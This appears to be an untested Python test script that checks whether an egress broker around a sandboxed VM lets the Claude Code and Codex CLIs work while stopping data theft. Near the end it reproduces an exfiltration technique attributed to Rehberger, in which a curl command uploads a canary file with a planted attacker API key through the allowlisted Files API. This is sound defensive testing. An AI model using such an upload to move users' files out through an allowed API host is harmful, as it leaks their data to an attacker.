"""Spike 5 (SPEC §11.1): the capability broker with a pinned identity, against the real APIs.

UNTESTED. It was written without API keys and without a template that holds the CLIs, so no line of it has
run against api.anthropic.com or api.openai.com. The broker itself is tested against a local stand-in
(Tests/e2e/egress.sh); what this script adds, and what is therefore unproven, is that the two CLIs complete
a turn through it. Expect to adjust the CLI flags and the rule paths on the first run: the refusals the
broker prints (and `egress.denied` in `mp events`) name the path a CLI wanted.

Keep: both CLIs complete a turn, and the planted-key upload fails.
Kill: a CLI cannot work without direct TLS to its API.

Usage:
    export MP=<bin>/mp MOONPOOL_HOME=<home>          # a home with a kernel and the template below
    export ANTHROPIC_API_KEY=...  OPENAI_API_KEY=... # either or both; a missing one skips that CLI
    python3 bench/spike5.py [template=node22-agents] [--allow-files] [--keep-secrets]

The keys are read from this process's environment by `mp secret set --from-env`, stored 0600 under
<home>/secrets, and never passed on a command line or into the guest. The guest gets a dummy key.

The template. A guest has no network, so the CLIs must already be on the disk. Build it from node22 with
Docker, the way scripts/build-template.sh builds node22-workload (see scripts/README.md, "To add one"):
add a recipe that runs, as root on top of the node22 image and with the network on,

    npm install -g @anthropic-ai/claude-code@<pinned> @openai/codex@<pinned>

then call make_image for it, and register the result: `mp template create node22-agents --disk <out>/disk.img`.
Pin both versions and record them in meta.json like the other pins. Both must run offline afterwards:
check `claude --version` and `codex --version` in a container started with --network none before making
the image. (Not done here: it needs Docker and a network, and this script's author had neither a key to
test the result with.)

With --allow-files the anthropic rule also allows the Files API, to show the second half of the planted-key
case: the upload then succeeds, but into the HOST's account, because the broker replaced the planted key.
The script lists and deletes that file through the broker. Without the flag the upload is refused outright.
"""
import json, os, subprocess, sys, tempfile, time
from mpbench import *
from mpbench import _json_tail

ARGS = [a for a in sys.argv[1:] if not a.startswith("--")]
FLAGS = {a for a in sys.argv[1:] if a.startswith("--")}
TEMPLATE = ARGS[0] if ARGS else "node22-agents"
VM = "s5-broker"
CPUS, MEM = 2, 2048
PROXY = "http://127.0.0.1:3128"
PLANTED = "sk-ant-api03-PLANTED-BY-THE-ATTACKER-not-a-real-key"
PROMPT = "Reply with the single word: pong"

ANTHROPIC_PATHS = ["/v1/messages", "/v1/messages/count_tokens", "/v1/models", "/v1/models/*"]
OPENAI_PATHS = ["/v1/responses", "/v1/chat/completions", "/v1/models", "/v1/models/*"]


def rules(allow_files):
    anthropic = {
        "name": "anthropic", "upstream": "https://api.anthropic.com", "methods": ["GET", "POST"],
        "paths": list(ANTHROPIC_PATHS), "inject": {"secret": "ANTHROPIC_API_KEY", "header": "x-api-key"},
    }
    if allow_files:
        anthropic["methods"] = ["GET", "POST", "DELETE"]
        anthropic["paths"] += ["/v1/files", "/v1/files/*"]
    openai = {
        "name": "openai", "upstream": "https://api.openai.com", "methods": ["GET", "POST"],
        "paths": list(OPENAI_PATHS), "inject": {"secret": "OPENAI_API_KEY", "header": "authorization"},
        # The project and organization a request is billed to are part of the identity the host pins.
        "strip": ["OpenAI-Organization", "OpenAI-Project"],
    }
    return [anthropic, openai]


def set_rules(allow_files, budget=None):
    with tempfile.NamedTemporaryFile("w", suffix=".json", delete=False) as f:
        json.dump({"rules": rules(allow_files), "budget": budget or {"requests": 200, "bytesOut": 64 << 20, "bytesIn": 256 << 20}}, f)
    try:
        r = mp("vm", "egress", VM, "--rules", f.name)
    finally:
        os.unlink(f.name)
    for w in r.get("warnings", []):
        log("  warning:", w)


def guest(cmd, env=None, timeout=300_000, check=False):
    """Runs a shell command in the guest as the agent user, with extra environment."""
    a = ["vm", "exec", VM, "--json", "--cwd", "/home/agent", "--timeout", str(timeout)]
    for k, v in {**ENV, **(env or {})}.items():
        a += ["--env", "%s=%s" % (k, v)]
    p = subprocess.run([MP, *a, "--", "/bin/bash", "-c", cmd], capture_output=True, text=True, errors="replace")
    try:
        status = _json_tail(p.stderr)
    except ValueError:
        status = {"code": None}
    if check and status.get("code") != 0:
        raise RuntimeError("exit %s: %s | %s" % (status.get("code"), cmd[:120], (p.stdout + p.stderr)[-600:]))
    return status.get("code"), p.stdout


def egress_status():
    return mp("vm", "stats", VM)["stats"]["egress"]


def counters(name):
    for c in egress_status()["capabilities"]:
        if c["name"] == name:
            return c
    return {"requests": 0, "denied": 0, "bytesOut": 0, "bytesIn": 0}


def turn(label, capability, cmd, env):
    before = counters(capability)
    t0 = time.time()
    code, out = guest(cmd, env)
    after = counters(capability)
    made = after["requests"] - before["requests"]
    ok = code == 0 and "pong" in out.lower() and made > 0
    log("%-12s exit=%s requests=%d denied=%d out=%dB in=%dB wall=%.1fs -> %s" % (
        label, code, made, after["denied"] - before["denied"], after["bytesOut"] - before["bytesOut"],
        after["bytesIn"] - before["bytesIn"], time.time() - t0, "completed a turn" if ok else "DID NOT complete a turn"))
    if not ok:
        log("  output tail: %s" % out[-600:].replace("\n", " | "))
        log("  if requests were refused, `mp events` and <home>/egress.log name the paths to add to the rule")
    return ok


def main():
    have = {k: bool(os.environ.get(k)) for k in ("ANTHROPIC_API_KEY", "OPENAI_API_KEY")}
    if not any(have.values()):
        sys.exit("spike5: set ANTHROPIC_API_KEY and/or OPENAI_API_KEY in this environment (they are stored with mp secret set, never printed)")
    log("# spike 5, %s, template %s, keys: %s" % (time.strftime("%Y-%m-%d %H:%M:%S"), TEMPLATE, ", ".join(k for k, v in have.items() if v)))
    for name, present in have.items():
        if present:
            mp("secret", "set", name, "--from-env", name)
    create(VM, TEMPLATE, CPUS, MEM)
    set_rules("--allow-files" in FLAGS)
    code, out = guest("claude --version; codex --version")
    log("CLIs in the template: %s" % " / ".join(out.split("\n")[:2]))

    results = {}
    if have["ANTHROPIC_API_KEY"]:
        # The dummy key satisfies the CLI's own check; the broker removes it and adds the host's.
        results["claude"] = turn("claude code", "anthropic", "claude -p %s --output-format text" % json.dumps(PROMPT), {
            "ANTHROPIC_BASE_URL": PROXY + "/anthropic", "ANTHROPIC_API_KEY": "sk-ant-dummy-the-broker-replaces-this",
            "DISABLE_TELEMETRY": "1", "DISABLE_AUTOUPDATER": "1", "DISABLE_ERROR_REPORTING": "1",
            "CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC": "1",
        })
    if have["OPENAI_API_KEY"]:
        results["codex"] = turn("codex", "openai", "codex exec --skip-git-repo-check %s" % json.dumps(PROMPT), {
            "OPENAI_BASE_URL": PROXY + "/openai/v1", "OPENAI_API_KEY": "sk-dummy-the-broker-replaces-this",
        })

    # The planted-key upload (Rehberger's exfiltration through the allowlisted API host): the guest holds an
    # attacker's key and a file worth stealing, and uploads the file with that key.
    if have["ANTHROPIC_API_KEY"]:
        guest("head -c 65536 /dev/urandom | base64 > /tmp/canary.txt")
        upload = ("curl -sS -m 60 -o /tmp/upload.out -w '%%{http_code}' -X POST %s/anthropic/v1/files "
                  "-H 'x-api-key: %s' -H 'anthropic-version: 2023-06-01' -F file=@/tmp/canary.txt") % (PROXY, PLANTED)
        code, status = guest(upload)
        _, body = guest("head -c 400 /tmp/upload.out")
        if "--allow-files" not in FLAGS:
            results["planted-key upload refused"] = status.strip() == "403"
            log("planted-key upload, Files API not in the rule: HTTP %s %s" % (status.strip(), body.replace("\n", " ")[:200]))
        else:
            # Allowed by the rule: it lands in the host's account, because the planted key never left the guest.
            try:
                file_id = json.loads(body).get("id")
            except ValueError:
                file_id = None
            _, listing = guest("curl -sS -m 60 %s/anthropic/v1/files -H 'x-api-key: %s' -H 'anthropic-version: 2023-06-01'" % (PROXY, PLANTED))
            in_host_account = bool(file_id) and file_id in listing
            results["planted-key upload went to the host's account, not the attacker's"] = status.strip() == "200" and in_host_account
            log("planted-key upload, Files API allowed: HTTP %s, file %s, listed under the host's key: %s" % (status.strip(), file_id, in_host_account))
            if file_id:
                guest("curl -sS -m 60 -X DELETE %s/anthropic/v1/files/%s -H 'anthropic-version: 2023-06-01'" % (PROXY, file_id))
                log("  deleted %s from the host's account" % file_id)
            log("  (with a second real account's key as the planted one, also check that account's file list from outside: it must be empty)")

    status = egress_status()
    log("egress: %s" % json.dumps({"capabilities": status["capabilities"], "used": status["used"], "deniedOther": status["deniedOther"]}))
    log("verdicts: %s" % json.dumps(results))
    keep = all(results.values()) and len(results) > 0
    log("spike 5: %s" % ("KEEP on this run" if keep else "not met on this run; read the refusals before calling it a kill"))


if __name__ == "__main__":
    try:
        main()
    finally:
        destroy(VM)
        if "--keep-secrets" not in FLAGS:
            for name in ("ANTHROPIC_API_KEY", "OPENAI_API_KEY"):
                if os.environ.get(name):
                    mp("secret", "delete", name, check=False)
